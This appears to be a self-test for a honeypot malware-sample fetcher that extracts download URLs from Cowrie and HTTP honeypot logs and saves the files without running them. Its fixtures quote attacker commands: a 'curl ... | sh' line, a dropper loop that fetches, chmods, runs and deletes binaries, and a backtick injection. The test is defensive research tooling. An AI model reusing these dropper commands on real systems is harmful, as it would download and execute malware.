#!/usr/bin/env python3
"""Self-check (no network): python3 test_fetcher.py"""
import base64

from fetcher import public_ip, urls_in

cmd = {"eventid": "cowrie.command.input", "input": "cd /tmp; wget -q http://203.0.113.5:8080/bins/x86 -O x; curl 198.51.100.7/a.sh | sh"}
assert urls_in("cowrie", cmd) == {"http://203.0.113.5:8080/bins/x86", "198.51.100.7/a.sh"}
assert urls_in("cowrie", {"eventid": "cowrie.login.failed", "input": "http://x.example/a"}) == set()
payload = b"GET /?c=wget+x HTTP/1.1\r\nHost: http://ignored.example/x\r\n\r\ncmd=`wget http://203.0.113.9/m.sh`"
assert urls_in("catchall", {"data": base64.b64encode(payload).decode()}) == {"http://203.0.113.9/m.sh"}
for bad in ("127.0.0.1", "10.1.2.3", "169.254.169.254", "192.168.1.1", "172.30.0.2", "localhost"):
    try:
        public_ip(bad)
        raise SystemExit(f"{bad} was accepted")
    except ValueError:
        pass
assert public_ip("1.1.1.1") == "1.1.1.1"
# Stage two: the downloads a fetched script names, with simple variable and loop expansion.
from fetcher import script_urls
script = b"""#!/bin/sh
u=http://203.0.113.5
cd /tmp || cd /var/run
for a in arm mips x86; do
  wget $u/bins/$a -O .x; chmod +x .x; ./.x; rm .x
done
curl -O http://198.51.100.7:81/second.sh
echo "see http://not-a-download.example/x"
"""
assert script_urls(script) == ["http://203.0.113.5/bins/arm", "http://203.0.113.5/bins/mips", "http://203.0.113.5/bins/x86",
                               "http://198.51.100.7:81/second.sh"], script_urls(script)
assert script_urls(b"\x7fELF\0wget http://203.0.113.5/x") == [] and script_urls(b"wget http://203.0.113.5/x " * 9000) == []

# End to end against a local server (the public-address check is what normally forbids this).
import functools, http.server, json, os, tempfile, threading
import fetcher
web, fetcher.OUT = tempfile.mkdtemp(), tempfile.mkdtemp()
os.makedirs(fetcher.OUT + "/samples")
srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(http.server.SimpleHTTPRequestHandler, directory=web))
threading.Thread(target=srv.serve_forever, daemon=True).start()
base = f"http://127.0.0.1:{srv.server_port}"
open(web + "/a.sh", "w").write(f"for a in b1 b2 b3 b4; do wget {base}/$a; done\nwget {base}/gone\n")
for n in ("b1", "b2", "b3", "b4"):
    open(f"{web}/{n}", "wb").write(b"\x7fELF\0" + n.encode())
fetcher.public_ip = lambda host: "127.0.0.1"
fetcher.PER_HOST_HOUR = 4
fetcher.process({base + "/a.sh"}, "cowrie", {"src_ip": "198.51.100.9", "session": "s"}, set(), fetcher.defaultdict(list), [])
recs = [json.loads(l) for l in open(fetcher.OUT + "/fetch.json")]
assert [(r["url"].rsplit("/", 1)[1], r["source"], r.get("status"), r.get("error")) for r in recs] == [
    ("a.sh", "cowrie", 200, None), ("b1", "script", 200, None), ("b2", "script", 200, None), ("b3", "script", 200, None),
    ("b4", "script", None, "rate limited"), ("gone", "script", None, "rate limited")], recs
assert all(r["parent"] == recs[0]["sha256"] and r["src_ip"] == "198.51.100.9" for r in recs[1:])
assert len(os.listdir(fetcher.OUT + "/samples")) == 4  # the script and three binaries, nothing executed
print("ok")
